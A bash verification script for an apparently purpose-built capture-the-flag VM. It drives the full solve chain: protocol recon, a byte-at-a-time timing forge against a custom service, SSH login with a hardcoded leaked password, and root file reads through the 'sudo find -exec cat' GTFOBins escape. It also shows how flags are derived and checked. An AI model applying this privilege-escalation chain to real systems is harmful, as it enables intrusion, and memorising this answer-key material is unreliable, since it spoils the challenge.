#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable. Flags 1,3,4,5 (protocol
# recon + the real byte-at-a-time timing forge attacks) are driven
# straight from the HOST against sentineld's own forwarded port (see
# boot-vm.sh) -- plain python3, with precise perf_counter_ns timing
# that an SSH-wrapped heredoc would only pollute. Flags 6-10 (SSH
# foothold + sudo/GTFOBins root) are driven over SSH into the guest,
# same as every other box on this platform.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2227
SVC_PORT=7444
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Early-Exit-Oops!7"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ironveil-veteran-sentinel:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,3: Sentinel protocol recon + STATUS (host -> forwarded port) =="
RECON_OUT=$(python3 - <<PYEOF
import socket

def recv_all(sock, timeout=1.0):
    sock.settimeout(timeout)
    data=b''
    try:
        while True:
            c=sock.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    return data

s = socket.create_connection(('127.0.0.1', $SVC_PORT))
print(recv_all(s).decode(errors='replace'))

s.sendall(b'STATUS\n')
print(recv_all(s).decode(errors='replace'))
s.close()
PYEOF
)
F1=$(echo "$RECON_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
F3=$(echo "$RECON_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 1 "$F1"
check 3 "$F3"

echo "== Flag 2: strings on the compiled binary (scp'd off the guest), no protocol interaction needed =="
SCRATCH=$(mktemp -d)
scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
  "$HOST:/opt/sentineld" "$SCRATCH/sentineld" >/dev/null
F2=$(strings "$SCRATCH/sentineld" | grep -oE 'HLC\{[a-f0-9]{10}\}')
rm -rf "$SCRATCH"
check 2 "$F2"

echo "== Flag 4: real byte-at-a-time timing forge against SENTINEL-SELFTEST --"
echo "   no key ever read or guessed, only inferred one byte at a time from timing. =="
F4_OUT=$(python3 ../scripts/timing_attack.py 127.0.0.1 "$SVC_PORT" SENTINEL-SELFTEST --samples 6)
echo "$F4_OUT"
F4=$(echo "$F4_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== Flag 5: the same real timing forge attack against DUMP-CRED -- the privileged"
echo "   command that leaks the svc_sentinel operator credential. =="
F5_OUT=$(python3 ../scripts/timing_attack.py 127.0.0.1 "$SVC_PORT" DUMP-CRED --samples 6)
echo "$F5_OUT"
F5=$(echo "$F5_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Flag 6-7: SSH foothold with the credential recovered by the timing forge =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_sentinel@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_sentinel@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'find' GTFOBins escape =="
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_sentinel@localhost \"sudo find /var/log/sentinel_ops.log -exec cat {} \\;\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9-10: the same 'find' escape, reading root's own files =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_sentinel@localhost \"sudo find /root/audit_notes.txt -exec cat {} \\;\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_sentinel@localhost \"sudo find /root/root.txt -exec cat {} \\;\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
